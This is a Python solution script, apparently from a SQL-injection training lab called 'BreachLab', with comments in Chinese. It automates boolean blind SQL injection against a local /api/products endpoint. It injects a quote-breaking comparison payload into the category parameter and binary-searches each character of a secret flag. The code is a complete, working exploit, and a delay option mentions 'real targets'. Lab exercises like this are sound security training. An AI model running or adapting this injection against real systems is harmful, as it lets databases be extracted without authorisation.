#!/usr/bin/env python3
"""03 · 布尔盲注自动化：二分法逐字符还原 secrets.blind_flag。

对应关卡：blind-sqli
原理：接口只返回“有商品/没有商品”两种状态，把每个字符的比较变成真/假问题。
用法：python scripts/python/03_sqli_blind.py [--base-url http://127.0.0.1:8401]
"""
from __future__ import annotations

import time

from common import build_parser, new_session, normalize_base, require_flag

TARGET_EXPR = "(SELECT value FROM secrets WHERE name='blind_flag')"


class BlindOracle:
    def __init__(self, session, base: str, timeout: float, delay: float = 0.0) -> None:
        self.session = session
        self.base = base
        self.timeout = timeout
        self.delay = delay
        self.requests = 0

    def greater(self, expression: str, number: int) -> bool:
        """询问数据库：expression > number 是否为真。"""
        payload = f"hardware' AND {expression} > {number} -- "
        response = self.session.get(
            f"{self.base}/api/products",
            params={"category": payload},
            timeout=self.timeout,
        )
        self.requests += 1
        if self.delay:
            time.sleep(self.delay)
        if not response.ok:
            raise SystemExit(f"[-] 盲注请求失败：HTTP {response.status_code} {response.text[:160]}")
        return len(response.json().get("items", [])) > 0

    def solve_int(self, expression: str, low: int, high: int) -> int:
        """在 [low, high] 内二分查找表达式的整数值。"""
        while low < high:
            middle = (low + high) // 2
            if self.greater(expression, middle):
                low = middle + 1
            else:
                high = middle
        return low


def main() -> None:
    parser = build_parser("BreachLab · 布尔盲注自动化")
    parser.add_argument("--delay", type=float, default=0.0, help="每次请求后的延迟秒数（真实目标建议 ≥0.2）")
    parser.add_argument("--max-length", type=int, default=80, help="最大长度上限")
    args = parser.parse_args()
    base = normalize_base(args.base_url)
    session = new_session(args)
    oracle = BlindOracle(session, base, args.timeout, args.delay)

    length = oracle.solve_int(f"length({TARGET_EXPR})", 1, args.max_length)
    print(f"[*] 盲注得到 flag 长度：{length}")

    flag = ""
    for position in range(1, length + 1):
        code = oracle.solve_int(f"unicode(substr({TARGET_EXPR},{position},1))", 32, 126)
        flag += chr(code)
        print(f"[*] {position:02d}/{length}: {flag}")
    print(f"[*] 共发送 {oracle.requests} 次请求")
    require_flag("blind-sqli", flag)


if __name__ == "__main__":
    main()
